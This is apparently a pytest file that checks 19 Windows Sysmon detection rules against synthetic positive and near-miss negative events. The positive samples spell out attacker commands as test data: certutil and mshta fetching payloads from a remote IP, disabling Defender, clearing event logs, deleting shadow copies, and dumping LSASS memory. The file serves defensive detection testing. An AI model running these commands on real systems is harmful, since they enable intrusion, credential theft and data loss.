# -*- coding: utf-8 -*-
"""S8.2 · 19 条规则的**正样本 + 负样本**矩阵（每条规则至少 2 个用例）。

设计约束（任务卡 S8.2）：

* 正样本：构造合成 Sysmon 事件 → 必须命中，且命中理由（rule/level/technique/
  detail）与 v1 权威实现 ``computer/Sysmon-Collector.ps1`` 的文案一致；
* 负样本：与正样本**只差一个条件**（用 ``_NEGATIVE`` 的覆盖字段显式保证，
  并断言差异字段只有一个）→ 必须不命中；
* **不使用** skip/xfail；只使用断言；
* 事件 ID 列取 v1 规则表声明的事件类型（R5=11、R6=3、R7=7、R16=13、R17=8、
  R18=10、R19=25，其余为 1），用于与 ``docs/v2/rule-matrix.md`` 逐行对照。

本文件是 pytest 函数风格，``unittest discover`` 不会把它计入既有 643 条基线。
"""
from __future__ import annotations

import sys
from pathlib import Path
from typing import Any, Dict, Tuple

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from core import rules_win  # noqa: E402

#: rule → (event_id, 正样本字段, 期望 detail 原文)
#: 期望 detail 直接取自 core.rules_win._detail_for（逐字镜像 PS detail scriptblock）。
POSITIVE: Dict[str, Tuple[int, Dict[str, Any], str]] = {
    'R1': (1, {
        'ParentImage': r'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE',
        'Image': r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
    }, '父进程 WINWORD.EXE 派生脚本宿主 powershell.exe'),
    'R2': (1, {
        'Image': r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
        'CommandLine': r'powershell -nop -enc SQBFAFgA',
    }, '命令行包含编码、隐藏窗口或动态执行特征'),
    'R3': (1, {
        'Image': r'C:\Windows\System32\certutil.exe',
        'CommandLine': r'certutil -urlcache -f http://198.51.100.7/payload.exe C:\Users\Public\p.exe',
    }, '命令行包含远程下载或落地特征'),
    'R4': (1, {
        'Image': r'C:\Windows\System32\reg.exe',
        'CommandLine': r'reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\ProgramData\u.exe',
    }, '命令行包含计划任务、服务或启动项注册'),
    'R5': (11, {
        'TargetFilename': (r'C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu'
                           r'\Programs\Startup\evil.exe'),
        'Image': r'C:\Users\Public\dropper.exe',
    }, r'可执行文件写入敏感目录：C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\evil.exe'),
    'R6': (3, {
        'Image': r'C:\Users\Public\a.exe',
        'DestinationIp': '198.51.100.9',
        'DestinationPort': '4444',
    }, '非系统进程连接 198.51.100.9:4444'),
    'R7': (7, {
        'Image': r'C:\Users\u\AppData\Local\Temp\loader.exe',
        'ImageLoaded': r'C:\Users\u\AppData\Local\Temp\evil.dll',
    }, r'DLL 从非常规路径加载：C:\Users\u\AppData\Local\Temp\evil.dll'),
    'R8': (1, {
        'Image': r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
        'CommandLine': 'Set-MpPreference -DisableRealtimeMonitoring $true',
    }, '命令行包含关闭杀软/防火墙或放宽执行策略（本机维护脚本的合法排除操作需在审计日志中核对）'),
    'R9': (1, {
        'Image': r'C:\Windows\System32\wevtutil.exe',
        'CommandLine': 'wevtutil cl Security',
    }, '命令行包含清除事件日志或删除 USN 日志'),
    'R10': (1, {
        'Image': r'C:\Windows\System32\vssadmin.exe',
        'CommandLine': 'vssadmin delete shadows /all /quiet',
    }, '命令行包含删除卷影或备份、关闭系统恢复（勒索软件典型前置动作）'),
    'R11': (1, {
        'Image': r'C:\Windows\System32\whoami.exe',
        'CommandLine': 'whoami /priv',
    }, '命令行包含账号或主机侦察（攻击链前期常见）'),
    'R12': (1, {
        'Image': r'C:\Users\Public\procdump64.exe',
        'CommandLine': r'procdump64.exe -ma lsass.exe C:\Users\Public\lsass.dmp',
    }, '命令行包含 LSASS 内存转储相关特征'),
    'R13': (1, {
        'Image': r'C:\Windows\System32\winrs.exe',
        'CommandLine': 'winrs -r:server01 cmd.exe /c whoami',
    }, '命令行包含远程服务或远程执行特征'),
    'R14': (1, {
        'Image': r'C:\Windows\System32\mshta.exe',
        'CommandLine': 'mshta http://198.51.100.7/a.hta',
    }, '命令行利用系统白名单程序代理执行（绕过应用控制）'),
    'R15': (1, {
        'Image': r'C:\Windows\System32\attrib.exe',
        'CommandLine': r'attrib +h +s C:\Users\Public\backdoor.exe',
    }, '命令行包含隐藏属性或篡改时间戳（隐藏痕迹）'),
    'R16': (13, {
        'TargetObject': r'HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater',
        'Image': r'C:\Windows\System32\reg.exe',
    }, r'注册表自启动项被写入：HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater'),
    'R17': (8, {
        'SourceImage': r'C:\Users\Public\inj.exe',
        'TargetImage': r'C:\Windows\System32\lsass.exe',
    }, '远程线程：inj.exe → lsass.exe'),
    'R18': (10, {
        'SourceImage': r'C:\Users\Public\dumper.exe',
        'TargetImage': r'C:\Windows\System32\lsass.exe',
        'GrantedAccess': '0x1410',
    }, '可疑进程访问 lsass：dumper.exe GrantedAccess=0x1410'),
    'R19': (25, {
        'Image': r'C:\Users\Public\stealth.exe',
        'Type': 'Image is replaced',
    }, '进程映像被篡改：stealth.exe Type=Image is replaced'),
}

#: rule → 负样本相对正样本**唯一改变**的字段（同形但只差一个条件）
NEGATIVE: Dict[str, Dict[str, Any]] = {
    'R1': {'ParentImage': r'C:\Windows\explorer.exe'},
    'R2': {'CommandLine': r'powershell -File C:\Ops\x.ps1'},
    'R3': {'CommandLine': (r'certutil -decode C:\Users\Public\a.b64 '
                           r'C:\Users\Public\a.exe')},
    'R4': {'CommandLine': (r'reg add HKLM\SOFTWARE\Vendor /v Name '
                           r'/d C:\ProgramData\u.exe')},
    'R5': {'TargetFilename': (r'C:\Users\u\AppData\Roaming\Microsoft\Windows\Start Menu'
                              r'\Programs\Startup\evil.txt')},
    'R6': {'DestinationPort': '443'},
    'R7': {'ImageLoaded': r'C:\Program Files\App\evil.dll'},
    'R8': {'CommandLine': 'Set-MpPreference -EnableRealtimeMonitoring $true'},
    'R9': {'CommandLine': 'wevtutil qe Security /c:5'},
    'R10': {'CommandLine': 'vssadmin list shadows'},
    'R11': {'CommandLine': 'whoami'},
    'R12': {'CommandLine': r'procdump64.exe -ma notepad.exe C:\Users\Public\n.dmp'},
    'R13': {'CommandLine': 'winrs server01 cmd.exe /c whoami'},
    'R14': {'CommandLine': r'mshta C:\Users\Public\local.hta'},
    'R15': {'CommandLine': r'attrib +h C:\Users\Public\backdoor.exe'},
    'R16': {'TargetObject': (r'HKCU\Software\Microsoft\Windows\CurrentVersion'
                             r'\RunX\Updater')},
    'R17': {'TargetImage': r'C:\Windows\System32\notepad.exe'},
    'R18': {'GrantedAccess': '0x1000'},
    'R19': {'Type': 'Image is modified'},
}


def _event(fields: Dict[str, Any], event_id: int) -> rules_win.SysmonEvent:
    return rules_win.normalize_sysmon_event(fields, event_id=event_id)


def _rules_for(event: rules_win.SysmonEvent) -> list:
    return [hit.rule for hit in rules_win.evaluate(event)]


def test_matrix_has_19_rows() -> None:
    assert tuple(POSITIVE) == rules_win.RULE_IDS
    assert tuple(NEGATIVE) == rules_win.RULE_IDS


def test_each_negative_differs_by_exactly_one_condition() -> None:
    """负样本必须同形，只差一个字段；否则矩阵会退化成“另一条事件”。"""
    for rule, override in NEGATIVE.items():
        positive = POSITIVE[rule][1]
        assert len(override) == 1, '%s 负样本改了 %d 个字段' % (rule, len(override))
        key = next(iter(override))
        assert key in positive, '%s 负样本字段 %s 不在正样本中' % (rule, key)
        assert override[key] != positive[key], '%s 负样本字段未变化' % rule
        changed = {k for k in positive if positive[k] != override.get(k, positive[k])}
        assert changed == {key}, '%s 只应改一个条件，实际 %r' % (rule, changed)


def test_positive_and_negative_for_all_19_rules() -> None:
    """一次性跑满 19×（正 + 负）并核对命中理由字段与 v1 一致。"""
    problems = []
    for rule in rules_win.RULE_IDS:
        event_id, fields, expected_detail = POSITIVE[rule]
        positive = _event(fields, event_id)
        assert rules_win.match_rule(rule, positive) is True, '%s 正样本未命中' % rule
        hits = {hit.rule: hit for hit in rules_win.evaluate(positive)}
        assert rule in hits, '%s 未出现在 evaluate() 结果中' % rule
        hit = hits[rule]
        meta = rules_win.RULE_META[rule]
        assert hit.rule_name == meta.name
        assert hit.level == meta.level
        assert hit.technique == meta.technique
        assert hit.detail == expected_detail, (rule, hit.detail)
        # 负样本：只改一个字段 → 必须不命中
        negative_fields = dict(fields)
        negative_fields.update(NEGATIVE[rule])
        negative = _event(negative_fields, event_id)
        assert rules_win.match_rule(rule, negative) is False, '%s 负样本命中（误报）' % rule
        if rule in _rules_for(negative):
            problems.append(rule)
    assert problems == [], '负样本被 evaluate() 命中：%r' % (problems,)
